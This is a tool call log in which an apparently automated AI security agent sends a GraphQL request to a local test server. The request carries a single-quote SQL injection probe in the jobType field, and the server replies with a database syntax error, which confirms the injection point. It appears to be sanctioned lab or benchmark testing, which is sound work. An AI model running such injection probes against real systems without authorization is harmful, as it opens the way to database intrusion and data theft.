# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2
- **Identifier**: jobs_sqli_single_quote
- **Call ID**: 3KfM41Jj7LFdNGQ9bNVFSGDnaOI

## Parameters

Parameter generation took **14.34s**

### Raw AI Response

``````````
{"@action":"call-tool","tool":"do_http_request","identifier":"jobs_sqli_single_quote","params":{"url":"http://127.0.0.1:32823/graphql/","method":"POST","content-type":"application/json","redirect-times":0,"timeout":15,"show-request":"yes"},"call_expectations":"~10s, success when response diverges from baseline {\"data\":{\"jobs\":[]}}; a 500 / SQL-syntax error or altered body size means the single quote reaches the SQL layer, confirming injection point on jobType"}

<|TOOL_PARAM_body_BViOi|>
{"query":"{ jobs(jobType: \"1'\") { __typename } }"}
<|TOOL_PARAM_body_END_BViOi|>
``````````

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"1''\") { __typename } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32823/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32823/graphql/)
[info] request packet (283 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32823
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 52

{"query":"{ jobs(jobType: \"1'\") { __typename } }"}
[info] remote 127.0.0.1:32823 is open
[info] dns: 288ns, connect: 339.331µs, server: 13.383942ms, total: 14.060421ms
[info] response: HTTP/1.1 200 OK (body size: 130)
[info] request packet [size:283] saved to /home/djx/yakit-projects/temp/http-request-1804319629.txt
[info] response packet [size:256] saved to /home/djx/yakit-projects/temp/http-response-3477807784.txt
[info] response packet (256 bytes):
HTTP/1.1 200 OK
date: Wed, 09 Dec 2026 02:13:10 GMT
server: uvicorn
content-type: application/json
Content-Length: 130

{"data": null, "errors": [{"message": "unrecognized token: \"'1''\"", "locations": [{"line": 1, "column": 3}], "path": ["jobs"]}]}
``````````

## STDERR

(empty)
